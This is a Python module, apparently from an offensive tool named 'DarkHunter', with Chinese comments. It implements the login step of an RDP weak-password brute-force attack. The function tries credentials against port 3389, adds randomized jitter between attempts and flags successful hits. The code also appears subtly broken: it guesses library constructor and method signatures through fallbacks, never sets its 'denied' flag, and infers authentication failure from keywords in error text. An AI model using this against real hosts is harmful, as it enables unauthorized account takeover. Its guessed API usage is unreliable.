#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""@Project : DarkHunter / @File : brute/tools/rdp_utils.py
@Author : 星澄河阮 / @Time : 2026/6/29
@脚本说明 : RDP 弱口令爆破协议层(走 rdpy 库, NLA + CredSSP/NTLM)

设计要点:
1. 协议层函数 try_rdp_login(host, port, user, password, timeout) -> LoginResult
2. 走 rdpy 库 (rdpy.core.rdp / rdpy.protocol.rdp), NLA + NTLM 协商
3. 异常分类:
   - rdpy 的认证失败异常 → DENIED
   - socket.timeout / OSError → UNREACHABLE
   - 其他 Exception → ERROR
4. 库缺失 graceful 退化: _try_import_rdpy 返 None, 让 CLI main() 启动期 sys.exit(2) 提示安装
5. **不暴露 WAF flag** — RDP 多包 CredSSP 复杂握手, WAF 探测无意义
6. 命中后立即 close 资源
"""
from __future__ import annotations

import logging
import socket
from typing import Optional

from .login_result import LoginResult, LoginStatus
from tools.result_writer import mask_credential  # v2.3.0 codereview: SUCCESS msg 源端遮蔽

logger = logging.getLogger(__name__)

# RDP 默认端口
DEFAULT_RDP_PORT = 3389


def _try_import_rdpy():
    """延迟导入 rdpy 库; 失败返 None, 留给 CLI main() 启动期 sys.exit(2) 提示安装.

    rdpy 1.x 的关键模块:
    - rdpy.protocol.rdp.rdp.RDPClient (RDP 客户端)
    - rdpy.core.rdp Negotiate + NTLM (NLA 协商)
    """
    try:
        from rdpy.protocol.rdp.rdp import RDPClient  # noqa: F401
        from rdpy.core import rdp as rdp_core
        return RDPClient, rdp_core
    except ImportError as e:
        logger.debug(f"rdpy 导入失败 (graceful 退化): {e}")
        return None, None


def try_rdp_login(host: str, port: int, user: str, password: str,
                  timeout: int = 10, delay: float = 0,
                  domain: str = "") -> LoginResult:
    """RDP 登录尝试(走 rdpy 库, NLA + NTLM)

    :param host: 目标主机
    :param port: 目标端口 (默认 3389)
    :param user: 用户名
    :param password: 密码
    :param timeout: 连接超时秒 (默认 10)
    :param delay: 每次尝试前 sleep 秒 (per-worker jitter)
    :param domain: Windows 域 (默认空, 本地账户)
    :return: LoginResult 4 态
    """
    # per-worker jitter
    if delay and delay > 0:
        import random
        import time
        time.sleep(delay * random.uniform(0.7, 1.3))

    RDPClient, rdp_core = _try_import_rdpy()
    if RDPClient is None:
        return LoginResult(
            status=LoginStatus.ERROR,
            password=password,
            error_msg="rdpy 未安装, 无法连接 RDP (pip install rdpy>=1.3)",
        )

    sock = None
    try:
        # 1) 建 TCP socket + 套接层 timeout
        sock = socket.create_connection((host, port), timeout=timeout)
        sock.settimeout(timeout)

        # 2) rdpy 协议栈: RDPClient(callbacks) + negotiate
        #    rdpy 1.x 风格: 构造一个简单的 RDPClient 实例, run 在 socket 上
        #    由于 rdpy 1.x 的 RDPClient 需要大量 callbacks (onReady / onClose / onUpdate / ...),
        #    这里用最小可行集: 只关心认证结果, 不进入 GUI 渲染。
        class _AuthOnlyCallback:
            """只关心登录结果, 不接受 RDP 渲染。"""
            def __init__(self):
                self.connected = False
                self.denied = False
                self.error_msg: Optional[str] = None
            def onReady(self):
                # 走到这里说明 NLA + NTLM 都过了
                self.connected = True
            def onClose(self):
                pass
            def onUpdate(self, surface):
                pass
            def onRedirect(self, *args, **kwargs):
                pass
            def onLogon(self, *args, **kwargs):
                pass

        cb = _AuthOnlyCallback()
        # 多数 rdpy 1.x 入口签名: RDPClient(socket, callback, server_name, ...).
        # 留出 kwargs 余地, 让参数名错时不直接抛。
        try:
            client = RDPClient(sock, cb, host)
        except TypeError:
            # 备用签名: 位置参数 (sock, cb) 或 (cb, host)
            try:
                client = RDPClient(sock, cb)
            except TypeError:
                client = RDPClient(cb, host)

        # 尝试 NLA 协商; rdpy 默认走 NLA (CredSSP/NTLM)
        try:
            client.start()
        except AttributeError:
            # 部分 rdpy 1.x 用 run() / connect()
            try:
                client.run()
            except AttributeError:
                client.connect()

        # 读 callback 结果 (rdpy 1.x 同步阻塞到协议结束)
        if cb.connected:
            return LoginResult(
                status=LoginStatus.SUCCESS,
                password=password,
                error_msg=f"[+] {host}:{port} RDP 命中! 用户: {user} | 密码: {mask_credential(password)}",
            )
        if cb.denied:
            return LoginResult(
                status=LoginStatus.DENIED,
                password=password,
                error_msg=f"凭据错: {cb.error_msg or 'authentication failed'}",
            )
        # 没明确 connected 也没 denied → 协议未到终点
        return LoginResult(
            status=LoginStatus.ERROR,
            password=password,
            error_msg=f"协议未完成: {cb.error_msg or 'unknown state'}",
        )
    except (socket.timeout, OSError) as e:
        return LoginResult(
            status=LoginStatus.UNREACHABLE,
            password=password,
            error_msg=f"网络错: {type(e).__name__}: {e}",
        )
    except Exception as e:
        # rdpy 的认证失败异常可能继承自 RuntimeError / 自定义
        # 简单做关键词匹配: 认证相关字样 → DENIED, 其它 → ERROR
        err_name = type(e).__name__
        err_str = str(e).lower()
        if any(kw in err_str for kw in ("auth", "credential", "logon", "password", "denied", "ntlm", "nla")):
            return LoginResult(
                status=LoginStatus.DENIED,
                password=password,
                error_msg=f"凭据错: {err_name}: {e}",
            )
        return LoginResult(
            status=LoginStatus.ERROR,
            password=password,
            error_msg=f"协议错: {err_name}: {e}",
        )
    finally:
        if sock is not None:
            try:
                sock.close()
            except Exception as e:
                logger.debug(f"socket close failed (fd likely released): {type(e).__name__}: {e}")
